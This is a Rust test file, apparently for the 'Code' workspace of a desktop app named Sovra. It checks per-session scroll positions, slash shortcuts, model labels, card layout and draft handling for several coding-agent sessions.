    let shows = |window: &gpui_kit::Window, index: usize| {
        let room = window.find("code-workspace-scroll").bounds();
        window
            .try_find(("code-prompt", index))
            .is_some_and(|prompt| {
                let bounds = prompt.bounds();
                bounds.bottom() > room.top() && bounds.top() < room.bottom()
            })
    };
    let open = |desk: &Desk, id: &str, title: &str, number: u32, cx: &mut TestAppContext| {
        desk.deliver(
            CodeEvent::Opened(numbered(number, id, title, Some("claude"))),
            cx,
        );
        desk.draw(cx, |_, _| ());
    };
    desk.draw(cx, |_, _| ());
    desk.draw(cx, |window, cx| {
        assert!(shows(window, 59), "a conversation opens at its newest line");
        // The person reads back to the start of the first agent's conversation.
        for _ in 0..200 {
            if shows(window, 0) {
                break;
            }
            window.scroll(
                "code-workspace-scroll",
                gpui_kit::ScrollDelta::Pixels(point(px(0.), px(400.))),
                cx,
            );
            window.render_frame(cx);
        }
        assert!(shows(window, 0) && !shows(window, 59));
    });
    // The other agent opens at its own newest line, not at the first one's place.
    open(&desk, "two", "Write the tests", 2, cx);
    desk.draw(cx, |window, _| {
        assert!(
            shows(window, 59) && !shows(window, 0),
            "another session's conversation starts at its newest line"
        );
    });
    // Back at the first agent, the place it was read to is still there.
    open(&desk, "one", "Fix the login page", 1, cx);
    desk.draw(cx, |window, _| {
        assert!(
            shows(window, 0) && !shows(window, 59),
            "coming back shows the place the person had read to"
        );
    });
    // And the second is still at its end.
    open(&desk, "two", "Write the tests", 2, cx);
    desk.draw(cx, |window, _| {
        assert!(shows(window, 59) && !shows(window, 0));
    });
    // A reader in the middle is left in the middle.
    desk.draw(cx, |window, cx| {
        for _ in 0..200 {
            if shows(window, 30) {
                break;
            }
            window.scroll(
                "code-workspace-scroll",
                gpui_kit::ScrollDelta::Pixels(point(px(0.), px(200.))),
                cx,
            );
            window.render_frame(cx);
        }
        assert!(shows(window, 30) && !shows(window, 59));
    });
    open(&desk, "one", "Fix the login page", 1, cx);
    open(&desk, "two", "Write the tests", 2, cx);
    desk.draw(cx, |window, _| {
        assert!(
            shows(window, 30) && !shows(window, 59) && !shows(window, 0),
            "a place in the middle is kept"
        );
    });
}

#[gpui_kit::test]
fn bring_in_and_update_copy_shortcuts_reach_the_agent_they_name(cx: &mut TestAppContext) {
    let desk = desk(cx, SIZES[1]);
    let copy = CodeSessionSummary {
        folder: "/projects/garden-copy".into(),
        worktree_root: Some("/projects/garden-copy".into()),
        project: Some(PROJECT.into()),
        ..numbered(3, "three", "Add a photo page", Some("codex"))
    };
    desk.deliver(CodeEvent::Opened(copy), cx);
    desk.drain();
    // An agent that works in the project itself has no copy to update: said where
    // the shortcut was typed, and nothing is sent.
    desk.draw(cx, |window, cx| type_and_send(window, "/update-copy 1", cx));
    assert!(
        !desk
            .drain()
            .iter()
            .any(|command| matches!(command, Command::Code(CodeCommand::FitToProject { .. }))),
    );
    desk.draw(cx, |window, _| {
        let said = window
            .find("code-error")
            .label()
            .unwrap_or_default()
            .to_owned();
        assert!(
            said.starts_with("No session number 1 works in its own copy."),
            "{said}"
        );
    });
    desk.draw(cx, |window, cx| type_and_send(window, "/bring-in 3", cx));
    let sent = desk.drain();
    assert!(
        !sent.contains(&Command::Code(CodeCommand::BringIn {
            session_id: "three".into(),
            include: Vec::new(),
        })),
        "{sent:?}"
    );
    assert!(
        !sent
            .iter()
            .any(|command| matches!(command, Command::Code(CodeCommand::Send { .. }))),
        "the shortcut is not sent to the agent: {sent:?}"
    );
    desk.draw(cx, |window, cx| {
        reveal(
            window,
            "code-workspace-scroll",
            "code-bring-cancel-three",
            cx,
        );
        window.click("code-bring-cancel-three", cx);
        window.render_frame(cx);
        assert!(window.try_find("code-bring-question-three").is_none());
    });
    assert!(
        !desk
            .drain()
            .iter()
            .any(|cmd| matches!(cmd, Command::Code(CodeCommand::BringIn { .. })))
    );
    // With no number, the agent that is open.
    desk.draw(cx, |window, cx| type_and_send(window, "/update-copy", cx));
    assert!(
        desk.drain()
            .contains(&Command::Code(CodeCommand::FitToProject {
                session_id: "three".into()
            }))
    );
}

fn model_key(id: &str) -> sovra_core::models::ModelKey {
    sovra_core::models::ModelKey {
        connection_id: "openrouter".into(),
        model_id: id.into(),
    }
}

/// Five agents: Sovra's own helper runs on Claude Haiku 5.5 and works, Grok names
/// Grok 4 among its own choices, and Claude and Codex have not said.
fn five_on_models(cx: &mut TestAppContext, at: (f32, f32, u16)) -> Desk {
    let desk = five(cx, at);
    desk.deliver(
        CodeEvent::ModelInUse {
            session_id: "five".into(),
            on: sovra_core::code::RanOn::Model(model_key("anthropic/claude-haiku-5.5")),
        },
        cx,
    );
    desk.deliver(
        CodeEvent::EngineOptions {
            session_id: "three".into(),
            options: vec![sovra_core::code::engine::EngineOption {
                id: "model".into(),
                name: "Model".into(),
                current: "grok-4".into(),
                choices: vec![sovra_core::code::engine::EngineChoice {
                    value: "grok-4".into(),
                    name: "Grok 4".into(),
                    description: String::new(),
                }],
            }],
        },
        cx,
    );
    desk.starts("five", cx);
    // Another model chosen while it works takes hold from its next step: until
    // then the one in use is named.
    desk.deliver(
        CodeEvent::ModelChanged {
            session_id: "five".into(),
            model: Some(model_key("google/gemini-3-flash")),
        },
        cx,
    );
    desk
}

#[gpui_kit::test]
fn every_session_names_the_model_it_runs_on_at_every_size(cx: &mut TestAppContext) {
    let says = |window: &mut gpui_kit::Window, cx: &mut gpui_kit::App, id: &str| {
        let row = format!("code-overview-row-{id}");
        reveal(window, "code-agents", row.clone(), cx);
        window
            .find(row)
            .label()
            .expect("the row says what it is")
            .to_owned()
    };
    for at in SIZES {
        let desk = five_on_models(cx, at);
        desk.draw(cx, |window, cx| {
            show_sessions(window, cx);
            let five = says(window, cx, "five");
            assert!(
                five.starts_with("Open Update the guide. Working.")
                    && five.contains("Claude Haiku 5.5"),
                "at {at:?}: {five}"
            );
            let three = says(window, cx, "three");
            assert!(three.contains("Grok 4"), "at {at:?}: {three}");
            let one = says(window, cx, "one");
            assert_eq!(
                one, "Open Fix the login page. Idle. Session 1 · Claude Code · Project folder · just now",
                "nothing is guessed for a helper that has not said, at {at:?}"
            );
        });
        desk.deliver(
            CodeEvent::TurnEnded {
                session_id: "five".into(),
                error: None,
                undoable: false,
            },
            cx,
        );
        desk.draw(cx, |window, cx| {
            let five = says(window, cx, "five");
            assert!(
                five.contains("Gemini 3 Flash"),
                "the chosen model is named once it takes hold, at {at:?}: {five}"
            );
        });
    }
}

#[gpui_kit::test]
fn every_agents_card_names_its_model_at_every_size(cx: &mut TestAppContext) {
    for at in SIZES {
        let desk = five_on_models(cx, at);
        desk.draw(cx, |window, cx| {
            show_panes(window, cx);
            if window.try_find(pane("five")).is_some() {
                assert_eq!(
                    window.find("code-agent-helper-five").label(),
                    Some("Done by Sovra, using Claude Haiku 5.5"),
                    "at {at:?}"
                );
                let card = window.find(pane("five")).bounds();
                let chip = window.find("code-agent-helper-five").bounds();
                assert!(
                    chip.right() <= card.right() + px(1.),
                    "the model's chip stays in its card at {at:?}: {chip:?} vs {card:?}"
                );
            } else {
                assert_eq!(
                    window.find("code-agent-row-five").label(),
                    Some(
                        "Session 5, Sovra, using Claude Haiku 5.5, Update the guide: Working. \
                         Show it here"
                    ),
                    "at {at:?}"
                );
            }
        });
    }
}

#[gpui_kit::test]
fn a_lone_idle_agent_keeps_its_folder_settings_and_editable_examples_near_the_box(
    cx: &mut TestAppContext,
) {
    for (at, mode) in SIZES.into_iter().chain([(1600., 2100., 100)]).zip([
        ThemeMode::Light,
        ThemeMode::Dark,
        ThemeMode::Light,
        ThemeMode::Dark,
        ThemeMode::Dark,
    ]) {
        let desk = desk_with(cx, at, &[numbered(1, "one", "New session", None)]);
        cx.update(|cx| Theme::change(mode, None, cx));
        desk.draw(cx, show_panes);
        desk.deliver(
            CodeEvent::Peeked {
                session_id: "one".into(),
                transcript: None,
                error: None,
            },
            cx,
        );
        desk.drain();
        desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            let card = window.find(pane("one")).bounds();
            let page = window.find("code-agents").bounds();
            let rem = window.rem_size();
            assert!(
                card.left() >= page.left() && card.right() <= page.right() + px(1.),
                "{at:?}"
            );
            if at.0 >= 1600. {
                assert!(
                    card.size.height < page.size.height * 0.75,
                    "no screen-sized empty card at {at:?}: {card:?}"
                );
                assert!(
                    (card.center().x - page.center().x).abs() < rem,
                    "a single session is centred"
                );
            }
            if window.try_find("code-agent-folder-one").is_none() {
                reveal(window, "code-agents", "code-agent-details-one", cx);
                window.click("code-agent-details-one", cx);
                window.render_frame(cx);
            }
            assert_eq!(
                window.find("code-agent-folder-one").label(),
                Some("Folder · /projects/garden")
            );
            assert_eq!(
                window.find("code-agent-permission-one").label(),
                Some("Permissions · Ask first")
            );
            reveal(window, "code-agents", "code-agent-explain-one", cx);
            window.click("code-agent-explain-one", cx);
            window.render_frame(cx);
        });
        let sent = desk.drain();
        assert!(sent.iter().any(|command| matches!(command, Command::Code(CodeCommand::SaveDraft{session_id, draft}) if session_id=="one" && draft.starts_with("Explain this project"))), "example saved at {at:?}: {sent:?}");
        assert!(
            !sent
                .iter()
                .any(|command| matches!(command, Command::Code(CodeCommand::Send { .. }))),
            "an example never starts work"
        );
        desk.draw(cx, |window, cx| {
            reveal(window, "code-agents", "code-agent-send-one", cx);
            window.click("code-agent-send-one", cx);
        });
        assert!(desk.drain().iter().any(|command| matches!(command, Command::Code(CodeCommand::Send{session_id, prompt}) if session_id=="one" && prompt.starts_with("Explain this project"))));
    }
}

#[gpui_kit::test]
fn expanding_agent_details_preserves_a_draft_and_shows_the_request(cx: &mut TestAppContext) {
    let desk = desk(cx, SIZES[2]);
    desk.starts("two", cx);
    desk.draw(cx, |window, cx| {
        show_panes(window, cx);
        window.click("code-agent-draft-one", cx);
        window.input("Keep this draft", cx);
        window.click("code-agent-details-two", cx);
        window.render_frame(cx);
        assert_eq!(
            window.find("code-agent-task-two").label(),
            Some("First request · Go")
        );
        window.click("code-agent-details-two", cx);
        window.render_frame(cx);
        assert!(window.try_find("code-agent-task-two").is_none());
        window.click("code-agent-send-one", cx);
    });
    assert!(desk.drain().contains(&Command::Code(CodeCommand::Send {
        session_id: "one".into(),
        prompt: "Keep this draft".into()
    })));
}

/// Goes to a control of Code with Tab.
fn tab_to(desk: &Desk, id: &str, cx: &mut TestAppContext) {
    let id = gpui_kit::SharedString::from(id.to_owned());
    for _ in 0..120 {
        let there = desk.draw(cx, |window, cx| {
            let there = window
                .try_find(id.clone())
                .is_some_and(|control| control.focused() == Some(true));
            if !there {
                window.press("tab", cx);
            }
            there
        });
        if there {
            return;
        }
    }
    panic!("Tab never reaches {id}");
}

fn enter_twice(desk: &Desk, cx: &mut TestAppContext) {
    for _ in 0..2 {
        desk.draw(cx, |window, cx| window.press("enter", cx));
    }
}

/// A line of the menu under `/` only puts its name into the box of a session, however
/// long Enter is held and also when it is pressed twice.
#[gpui_kit::test]
fn enter_held_on_a_line_of_the_menu_of_a_session_sends_nothing(cx: &mut TestAppContext) {
    for at in SIZES {
        let desk = desk(cx, at);
        desk.draw(cx, |window, cx| {
            reveal(window, "code-composer", "code-draft", cx);
            window.click("code-draft", cx);
            window.input("/codin", cx);
        });
        desk.drain();
        tab_to(&desk, "code-slash-coding", cx);
        let enter = gpui_kit::Keystroke::parse("enter").unwrap();
        for _ in 0..4 {
            desk.draw(cx, |window, cx| {
                window.dispatch_event(
                    gpui_kit::PlatformInput::KeyDown(gpui_kit::KeyDownEvent {
                        keystroke: enter.clone(),
                        is_held: false,
                        prefer_character_input: false,
                    }),
                    cx,
                );
            });
        }
        desk.draw(cx, |window, cx| {
            window.dispatch_event(
                gpui_kit::PlatformInput::KeyUp(gpui_kit::KeyUpEvent {
                    keystroke: enter.clone(),
                }),
                cx,
            );
        });
        enter_twice(&desk, cx);
        assert_eq!(desk.drain(), Vec::<Command>::new(), "at {at:?}");
        // The name is in the box, and Enter there sends it with what is written after it.
        desk.draw(cx, |window, cx| {
            assert!(window.try_find("code-slash-menu").is_none(), "at {at:?}");
            reveal(window, "code-composer", "code-draft", cx);
            window.click("code-draft", cx);
            window.input("a todo app", cx);
            window.press("enter", cx);
        });
        let sent = desk.drain().into_iter().find_map(|command| match command {
            Command::Code(CodeCommand::Send { prompt, .. }) => Some(prompt),
            _ => None,
        });
        assert_eq!(sent.as_deref(), Some("@coding a todo app"), "at {at:?}");
    }
}
